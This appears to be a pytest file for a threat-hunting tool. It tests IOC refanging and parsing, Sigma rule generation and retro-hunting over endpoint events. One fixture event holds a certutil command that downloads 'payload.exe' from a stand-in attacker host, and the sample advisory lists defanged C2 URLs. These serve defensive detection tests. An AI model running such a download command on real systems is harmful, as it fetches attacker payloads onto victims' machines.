"""Tests for Milestone 5: IOC refanging, Sigma rule generation, and retro-hunt."""

from __future__ import annotations

from pathlib import Path

from hosthunt.ioc import import_and_hunt, parse_iocs_from_text, refang_text
from hosthunt.models import NormalizedEvent
from hosthunt.storage import Storage


def test_refang_text_and_parse_iocs() -> None:
    report = """
    Threat Advisory: Observed dropper SHA256
    275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f
    communicating with hxxps://evil-c2[.]example[.]com/stage1.ps1
    and fallback C2 hxxp[:]//185.220.101.45/beacon (also seen: backup(dot)evil-c2(dot)org).
    Ignore internal 192.168.1.50 and duplicate 185.220.101.45.
    """
    refanged = refang_text(report)
    assert "https://evil-c2.example.com/stage1.ps1" in refanged
    assert "http://185.220.101.45/beacon" in refanged
    assert "backup.evil-c2.org" in refanged

    iocs = parse_iocs_from_text(report)
    pairs = {(i.ioc_type, i.value) for i in iocs}
    assert ("sha256", "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f") in pairs
    assert ("domain", "evil-c2.example.com") in pairs
    assert ("domain", "backup.evil-c2.org") in pairs
    assert ("ip", "185.220.101.45") in pairs
    assert ("ip", "192.168.1.50") not in pairs
    # Deduplicated
    assert sum(1 for i in iocs if i.ioc_type == "ip" and i.value == "185.220.101.45") == 1


def test_ioc_import_generates_sigma_rules_and_retro_hunts(tmp_path: Path) -> None:
    ioc_file = tmp_path / "advisory.txt"
    ioc_file.write_text(
        """
        hxxp://c2-drop[.]bad-actor[.]test/payload.exe
        185.220.101.45
        44d88612fea8a8f36de82e1278abb02f
        """,
        encoding="utf-8",
    )

    gen_dir = tmp_path / "rules" / "generated"
    db_path = tmp_path / "hunt.db"

    with Storage(db_path) as db:
        db.insert_events(
            [
                NormalizedEvent(
                    timestamp="2024-05-01T08:15:00Z",
                    host="WS-ACCT-02",
                    event_id=1,
                    process_guid="{p-1}",
                    image=r"C:\Windows\System32\certutil.exe",
                    command_line="certutil -urlcache -f http://c2-drop.bad-actor.test/payload.exe C:\\Temp\\p.exe",
                    hashes={"MD5": "44d88612fea8a8f36de82e1278abb02f"},
                    user="CORP\\bob",
                ),
                NormalizedEvent(
                    timestamp="2024-05-01T08:16:00Z",
                    host="WS-ACCT-02",
                    event_id=3,
                    process_guid="{p-1}",
                    image=r"C:\Windows\System32\certutil.exe",
                    dest_ip="185.220.101.45",
                    dest_port=80,
                    user="CORP\\bob",
                ),
                NormalizedEvent(
                    timestamp="2024-05-01T09:00:00Z",
                    host="WS-HR-01",
                    event_id=1,
                    process_guid="{p-2}",
                    image=r"C:\Windows\System32\notepad.exe",
                    command_line="notepad.exe readme.txt",
                ),
            ]
        )

        summary = import_and_hunt(ioc_file, storage=db, generated_dir=gen_dir)

        assert len(summary.imported_iocs) >= 4
        assert summary.newly_stored_count == len(summary.imported_iocs)
        assert any(p.name == "imported_hashes.yml" for p in summary.generated_rule_files)
        assert any(p.name == "imported_ips.yml" for p in summary.generated_rule_files)
        assert any(p.name == "imported_domains.yml" for p in summary.generated_rule_files)
        assert any(p.name == "imported_urls.yml" for p in summary.generated_rule_files)

        # Matches should identify WS-ACCT-02 at 08:15 and 08:16, never WS-HR-01
        assert len(summary.matches) >= 3
        assert all(m.host == "WS-ACCT-02" for m in summary.matches)
        assert any(m.timestamp == "2024-05-01T08:15:00Z" for m in summary.matches)
        assert any(m.timestamp == "2024-05-01T08:16:00Z" for m in summary.matches)
